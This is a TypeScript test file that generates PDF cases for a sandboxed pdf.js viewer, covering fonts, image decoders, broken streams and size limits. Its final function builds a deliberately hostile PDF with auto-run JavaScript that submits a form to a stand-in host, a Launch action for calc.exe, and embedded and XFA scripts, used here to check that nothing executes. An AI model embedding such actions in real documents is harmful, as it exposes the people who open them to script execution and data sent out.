// The PDF viewer corpus (council ruling, B1 and the process list). Each case is a PDF made
// here from the small streams beside this file (make-streams.py), so no PDF is committed.
// src/lib/pdf-viewer-corpus.test.ts opens each in the real frame under the app's CSP;
// src/lib/pdf-viewer-corpus-node.test.ts checks in Node that each one exercises the pdf.js
// path it is meant to (the warning it must raise, or the pixels it must decode).
import { readFileSync } from 'node:fs';
import path from 'node:path';
import { deflateSync } from 'node:zlib';
import { fileURLToPath } from 'node:url';

const here = path.dirname(fileURLToPath(import.meta.url));
const stream = (name: string): Buffer => readFileSync(path.join(here, name));

/** A minimal PDF writer: numbered objects, an xref table, a trailer. */
export class PdfWriter {
  private readonly bodies: Array<Buffer | null> = [];

  reserve(): number {
    this.bodies.push(null);
    return this.bodies.length;
  }

  set(n: number, body: string | Buffer): number {
    this.bodies[n - 1] = Buffer.isBuffer(body) ? body : Buffer.from(body, 'latin1');
    return n;
  }

  add(body: string | Buffer): number {
    return this.set(this.reserve(), body);
  }

  /** A stream object; `dict` is the dictionary's entries without /Length. */
  stream(dict: string, data: Buffer): number {
    return this.add(Buffer.concat([Buffer.from(`<< ${dict} /Length ${data.length} >>\nstream\n`, 'latin1'), data, Buffer.from('\nendstream', 'latin1')]));
  }

  finish(root: number): Buffer {
    const parts: Buffer[] = [Buffer.from('%PDF-1.7\n%\xe2\xe3\xcf\xd3\n', 'latin1')];
    let at = parts[0].length;
    const offsets: number[] = [];
    this.bodies.forEach((body, i) => {
      if (!body) throw new Error(`object ${i + 1} reserved but never set`);
      offsets.push(at);
      const chunk = Buffer.concat([Buffer.from(`${i + 1} 0 obj\n`, 'latin1'), body, Buffer.from('\nendobj\n', 'latin1')]);
      parts.push(chunk);
      at += chunk.length;
    });
    const xref = [`xref\n0 ${offsets.length + 1}\n0000000000 65535 f \n`, ...offsets.map((o) => `${String(o).padStart(10, '0')} 00000 n \n`)].join('');
    parts.push(Buffer.from(`${xref}trailer\n<< /Size ${offsets.length + 1} /Root ${root} 0 R >>\nstartxref\n${at}\n%%EOF\n`, 'latin1'));
    return Buffer.concat(parts);
  }
}

type PageSpec = { width: number; height: number; content: string; resources: string; annots?: number[] };

/** One-page (or more) document; `catalogExtra` is added to the catalog dictionary. */
export function makePdf(build: (w: PdfWriter) => { pages: PageSpec[]; catalogExtra?: string }): Buffer {
  const w = new PdfWriter();
  const catalog = w.reserve();
  const pagesRef = w.reserve();
  const { pages, catalogExtra = '' } = build(w);
  const kids = pages.map((p) => {
    const content = w.stream('', Buffer.from(p.content, 'latin1'));
    const annots = p.annots?.length ? ` /Annots [${p.annots.map((a) => `${a} 0 R`).join(' ')}]` : '';
    return w.add(`<< /Type /Page /Parent ${pagesRef} 0 R /MediaBox [0 0 ${p.width} ${p.height}] /Resources ${p.resources} /Contents ${content} 0 R${annots} >>`);
  });
  w.set(pagesRef, `<< /Type /Pages /Kids [${kids.map((k) => `${k} 0 R`).join(' ')}] /Count ${kids.length} >>`);
  w.set(catalog, `<< /Type /Catalog /Pages ${pagesRef} 0 R${catalogExtra} >>`);
  return w.finish(catalog);
}

/** A JBIG2 embedded stream (no file header): page information and one MMR generic region. */
export function jbig2FromG4(g4: Buffer, width: number, height: number): Buffer {
  const header = (num: number, type: number, length: number) => {
    const b = Buffer.alloc(11);
    b.writeUInt32BE(num, 0);
    b[4] = type; // page association in one byte
    b[5] = 0x00; // no referred-to segments
    b[6] = 1; // page 1
    b.writeUInt32BE(length, 7);
    return b;
  };
  const page = Buffer.alloc(19);
  page.writeUInt32BE(width, 0);
  page.writeUInt32BE(height, 4);
  // resolution 0, flags 0, striping 0
  const region = Buffer.alloc(18);
  region.writeUInt32BE(width, 0);
  region.writeUInt32BE(height, 4);
  // x 0, y 0, combination operator 0; then the generic region flags: MMR
  region[17] = 0x01;
  const data = Buffer.concat([region, g4]);
  return Buffer.concat([header(0, 48, page.length), page, header(1, 39, data.length), data, header(2, 49, 0)]);
}

/** What a corpus case must do in the viewer. */
export type CorpusExpect = {
  /** The frame must raise the images notice (B1). */
  notice?: boolean;
  /** Either renders with its pixel checks passing, or raises the notice. */
  renderOrNotice?: boolean;
  /** Text the text layer must hold. */
  text?: string;
  /** Points in PDF space (page 1) and the colour expected there. */
  pixels?: Array<{ x: number; y: number; rgb: [number, number, number] }>;
  /** Asset names the frame must ask for. */
  assets?: string[];
  /** Open with raw pixels from the start. */
  raw?: boolean;
  /** The largest the page canvas may be, in bytes. */
  maxCanvasBytes?: number;
  /** The pdf.js warning (prefix) the Node check expects, if any. */
  warning?: string;
};

export type CorpusCase = { name: string; pdf: () => Buffer; width: number; height: number; expect: CorpusExpect };

const RED: [number, number, number] = [255, 0, 0];
const BLUE: [number, number, number] = [0, 0, 255];
const BLACK: [number, number, number] = [0, 0, 0];
const WHITE: [number, number, number] = [255, 255, 255];

const imagePage = (w: PdfWriter, image: number, cm: string, before = '') =>
  ({ width: 612, height: 792, resources: `<< /XObject << /Im1 ${image} 0 R >> >>`, content: `${before}q ${cm} cm /Im1 Do Q` });

const RED_BLUE_PIXELS = [{ x: 178, y: 492, rgb: RED }, { x: 434, y: 492, rgb: BLUE }];
const SQUARE_PIXELS = [{ x: 306, y: 492, rgb: BLACK }, { x: 134, y: 664, rgb: WHITE }];
const G4_PARMS = '/DecodeParms << /K -1 /Columns 64 /Rows 64 >>';

/** A grey scan: white, with a black band across the middle third of its rows. */
function scan(width: number, height: number): Buffer {
  const pixels = Buffer.alloc(width * height, 255);
  pixels.fill(0, Math.floor(height / 3) * width, Math.floor((2 * height) / 3) * width);
  return deflateSync(pixels, { level: 9 });
}

export const CORPUS: CorpusCase[] = [
  {
    name: 'text in a standard font',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const font = w.add('<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>');
      return { pages: [{ width: 612, height: 792, resources: `<< /Font << /F1 ${font} 0 R >> >>`, content: 'BT /F1 36 Tf 72 700 Td (Deft corpus text) Tj ET' }] };
    }),
    expect: { text: 'Deft corpus text', assets: ['LiberationSans-Regular.ttf'] },
  },
  {
    name: 'Japanese text through a predefined cMap',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const descriptor = w.add('<< /Type /FontDescriptor /FontName /KozMinPr6N-Regular /Flags 4 /FontBBox [0 -200 1000 900] /ItalicAngle 0 /Ascent 880 /Descent -120 /CapHeight 700 /StemV 80 >>');
      const cid = w.add(`<< /Type /Font /Subtype /CIDFontType0 /BaseFont /KozMinPr6N-Regular /CIDSystemInfo << /Registry (Adobe) /Ordering (Japan1) /Supplement 6 >> /FontDescriptor ${descriptor} 0 R >>`);
      const font = w.add(`<< /Type /Font /Subtype /Type0 /BaseFont /KozMinPr6N-Regular /Encoding /UniJIS-UCS2-H /DescendantFonts [${cid} 0 R] >>`);
      return { pages: [{ width: 612, height: 792, resources: `<< /Font << /F1 ${font} 0 R >> >>`, content: 'BT /F1 36 Tf 72 700 Td <65E5672C> Tj ET' }] };
    }),
    expect: { text: '日本', assets: ['UniJIS-UCS2-H.bcmap'] },
  },
  {
    name: 'a JPEG photo',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const image = w.stream('/Type /XObject /Subtype /Image /Width 64 /Height 48 /ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /DCTDecode', stream('red-blue.jpg'));
      return { pages: [imagePage(w, image, '512 0 0 384 50 300')] };
    }),
    expect: { pixels: RED_BLUE_PIXELS },
  },
  {
    name: 'a JPEG 2000 photo',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const image = w.stream('/Type /XObject /Subtype /Image /Width 64 /Height 48 /Filter /JPXDecode', stream('red-blue.j2k'));
      return { pages: [imagePage(w, image, '512 0 0 384 50 300')] };
    }),
    expect: { pixels: RED_BLUE_PIXELS, assets: ['openjpeg.wasm'] },
  },
  {
    // pdf.js 6.5 decodes CCITT through jbig2.wasm too.
    name: 'a CCITT Group 4 scan',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const image = w.stream(`/Type /XObject /Subtype /Image /Width 64 /Height 64 /ColorSpace /DeviceGray /BitsPerComponent 1 /Filter /CCITTFaxDecode ${G4_PARMS}`, stream('square.g4'));
      return { pages: [imagePage(w, image, '384 0 0 384 114 300')] };
    }),
    expect: { pixels: SQUARE_PIXELS, assets: ['jbig2.wasm'] },
  },
  {
    name: 'a JBIG2 scan',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const image = w.stream('/Type /XObject /Subtype /Image /Width 64 /Height 64 /ColorSpace /DeviceGray /BitsPerComponent 1 /Filter /JBIG2Decode', jbig2FromG4(stream('square.g4'), 64, 64));
      return { pages: [imagePage(w, image, '384 0 0 384 114 300')] };
    }),
    expect: { pixels: SQUARE_PIXELS, assets: ['jbig2.wasm'] },
  },
  {
    name: 'a 1-bit image mask',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const image = w.stream(`/Type /XObject /Subtype /Image /Width 64 /Height 64 /ImageMask true /Filter /CCITTFaxDecode ${G4_PARMS}`, stream('square.g4'));
      return { pages: [imagePage(w, image, '384 0 0 384 114 300', '1 0 0 rg ')] };
    }),
    expect: { pixels: [{ x: 306, y: 492, rgb: RED }, { x: 134, y: 664, rgb: WHITE }] },
  },
  {
    // pdf.js uses qcms only with useWorkerFetch, which is off: the image uses its Alternate.
    name: 'an image with an ICC profile',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const icc = w.stream('/N 3 /Alternate /DeviceRGB', stream('srgb.icc'));
      const pixels = Buffer.alloc(64 * 48 * 3);
      for (let y = 0; y < 48; y += 1) for (let x = 0; x < 64; x += 1) pixels.set(x < 32 ? RED : BLUE, (y * 64 + x) * 3);
      const image = w.stream(`/Type /XObject /Subtype /Image /Width 64 /Height 48 /ColorSpace [/ICCBased ${icc} 0 R] /BitsPerComponent 8 /Filter /FlateDecode`, deflateSync(pixels));
      return { pages: [imagePage(w, image, '512 0 0 384 50 300')] };
    }),
    expect: { pixels: RED_BLUE_PIXELS },
  },
  {
    // A PostScript (type 4) tint transform: pdf.js compiles it to WebAssembly in memory, which
    // the frame allows with 'wasm-unsafe-eval' (council ruling 3) and nothing else.
    name: 'a spot colour through a PostScript function',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const fn = w.stream('/FunctionType 4 /Domain [0 1] /Range [0 1 0 1 0 1]', Buffer.from('{ 0 0 }', 'latin1'));
      return { pages: [{ width: 612, height: 792, resources: `<< /ColorSpace << /CS1 [/Separation /Spot /DeviceRGB ${fn} 0 R] >> >>`, content: '/CS1 cs 1 scn 100 100 200 200 re f' }] };
    }),
    expect: { pixels: [{ x: 200, y: 200, rgb: RED }, { x: 400, y: 500, rgb: WHITE }] },
  },
  {
    name: 'an image over the size limit',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const image = w.stream('/Type /XObject /Subtype /Image /Width 8000 /Height 6000 /ColorSpace /DeviceGray /BitsPerComponent 8 /Filter /FlateDecode', deflateSync(Buffer.alloc(64, 200)));
      return { pages: [imagePage(w, image, '512 0 0 384 50 300')] };
    }),
    expect: { notice: true, warning: 'Image exceeded maximum allowed size and was removed.' },
  },
  {
    name: 'a broken small inline image',
    width: 612, height: 792,
    pdf: () => makePdf(() => ({
      pages: [{
        width: 612, height: 792, resources: '<< >>',
        content: `q 200 0 0 200 200 400 cm BI /W 8 /H 8 /BPC 8 /CS /RGB /F /DCT ID ${'\xff\xd8\xff\xdb\x00\x43\x00'}${'\x07'.repeat(40)}\xff\xd9 EI Q`,
      }],
    })),
    expect: { notice: true, warning: 'Unable to decode inline image: ' },
  },
  {
    // A 300 dpi A4 JBIG2 mask scan cut short inside its first segment (a truncated upload).
    // A JBIG2 stream that is garbage from its first byte decodes to a blank page with no
    // warning at all; that is a known limit, reported, not a corpus case.
    name: 'a 1-bit image mask scan that fails to decode',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const image = w.stream('/Type /XObject /Subtype /Image /Width 2480 /Height 3508 /ImageMask true /Filter /JBIG2Decode', jbig2FromG4(stream('square.g4'), 2480, 3508).subarray(0, 13));
      return { pages: [imagePage(w, image, '612 0 0 792 0 0', '0 0 0 rg ')] };
    }),
    expect: { notice: true, warning: 'getOperatorList - ignoring XObject: ' },
  },
  {
    // Index 5: the parser drops a stream it cannot open (NullStream).
    name: 'an image mask with broken Flate data',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const image = w.stream('/Type /XObject /Subtype /Image /Width 64 /Height 64 /ImageMask true /Filter /FlateDecode', Buffer.from('this is not deflate data', 'latin1'));
      return { pages: [imagePage(w, image, '384 0 0 384 114 300', '0 0 0 rg ')] };
    }),
    expect: { notice: true, warning: 'Invalid stream: ' },
  },
  {
    // Index 6: a filter pdf.js does not know passes the bytes through raw.
    name: 'an image with an unknown filter',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const image = w.stream('/Type /XObject /Subtype /Image /Width 64 /Height 48 /ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /DeftMadeUpDecode', Buffer.alloc(64, 7));
      return { pages: [imagePage(w, image, '512 0 0 384 50 300')] };
    }),
    expect: { notice: true, warning: 'Filter "DeftMadeUpDecode" is not supported.' },
  },
  {
    name: 'a page with the largest MediaBox',
    width: 14400, height: 14400,
    pdf: () => makePdf(() => ({ pages: [{ width: 14400, height: 14400, resources: '<< >>', content: '1 0 0 rg 6000 6000 2400 2400 re f' }] })),
    expect: { pixels: [{ x: 7200, y: 7200, rgb: RED }, { x: 1000, y: 1000, rgb: WHITE }], maxCanvasBytes: 64 * 1024 * 1024 },
  },
  {
    name: 'a 600 dpi A4 scan (35 MP) on the default path',
    width: 595, height: 842,
    pdf: () => makePdf((w) => {
      const image = w.stream('/Type /XObject /Subtype /Image /Width 4961 /Height 7016 /ColorSpace /DeviceGray /BitsPerComponent 8 /Filter /FlateDecode', scan(4961, 7016));
      return { pages: [{ width: 595, height: 842, resources: `<< /XObject << /Im1 ${image} 0 R >> >>`, content: 'q 595 0 0 842 0 0 cm /Im1 Do Q' }] };
    }),
    expect: { pixels: [{ x: 297, y: 421, rgb: BLACK }, { x: 297, y: 780, rgb: WHITE }, { x: 297, y: 60, rgb: WHITE }] },
  },
  {
    name: 'a 20 MP image with raw pixels',
    width: 612, height: 792,
    pdf: () => makePdf((w) => {
      const image = w.stream('/Type /XObject /Subtype /Image /Width 5000 /Height 4000 /ColorSpace /DeviceGray /BitsPerComponent 8 /Filter /FlateDecode', scan(5000, 4000));
      return { pages: [imagePage(w, image, '512 0 0 384 50 300')] };
    }),
    expect: { raw: true, renderOrNotice: true, pixels: [{ x: 306, y: 492, rgb: BLACK }, { x: 306, y: 660, rgb: WHITE }] },
  },
];

/** A document that tries everything a PDF can try: none of it may do anything here. */
export function hostilePdf(): Buffer {
  return makePdf((w) => {
    const font = w.add('<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>');
    const js = w.add('<< /S /JavaScript /JS (app.alert\\(1\\); this.submitForm\\("https://example.invalid/submit"\\); app.launchURL\\("https://example.invalid/launch", true\\);) >>');
    const link = w.add('<< /Type /Annot /Subtype /Link /Rect [0 0 612 792] /Border [0 0 0] /A << /S /URI /URI (https://example.invalid/link) >> >>');
    const launch = w.add('<< /Type /Annot /Subtype /Link /Rect [0 0 306 396] /A << /S /Launch /F (calc.exe) >> >>');
    const field = w.add('<< /Type /Annot /Subtype /Widget /FT /Tx /T (name) /Rect [72 600 300 630] /AA << /Fo << /S /JavaScript /JS (app.alert\\(2\\)) >> >> >>');
    const embedded = w.stream('/Type /EmbeddedFile', Buffer.from('<script>alert(3)</script>', 'latin1'));
    const xfa = w.stream('', Buffer.from('<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/"><template><subform><field name="x"><event activity="initialize"><script contentType="application/x-javascript">app.alert(4)</script></event></field></subform></template></xdp:xdp>', 'latin1'));
    return {
      pages: [{
        width: 612, height: 792, resources: `<< /Font << /F1 ${font} 0 R >> >>`,
        content: 'BT /F1 24 Tf 72 700 Td (Nothing here may run.) Tj ET', annots: [link, launch, field],
      }],
      catalogExtra: ` /OpenAction ${js} 0 R /AcroForm << /Fields [${field} 0 R] /XFA ${xfa} 0 R /NeedsRendering true >>`
        + ` /Names << /EmbeddedFiles << /Names [(page.html) << /Type /Filespec /F (page.html) /EF << /F ${embedded} 0 R >> >>] >> /JavaScript << /Names [(x) ${js} 0 R] >> >>`,
    };
  });
}
